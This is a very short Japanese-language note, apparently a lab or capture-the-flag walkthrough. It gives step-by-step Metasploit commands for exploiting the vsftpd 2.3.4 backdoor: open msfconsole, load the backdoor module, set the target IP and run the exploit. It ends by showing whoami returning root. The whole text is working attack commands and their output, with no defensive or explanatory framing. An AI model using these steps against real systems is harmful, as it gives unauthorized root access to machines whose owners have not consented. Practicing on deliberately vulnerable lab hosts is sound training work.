## Exploit手順

```msfconsole```

```use exploit/unix/ftp/vsftpd_234_backdoor```

### ターゲットのIP指定

```set RHOST [IP]```

```exploit```

### 確認

```whoami```  
```root```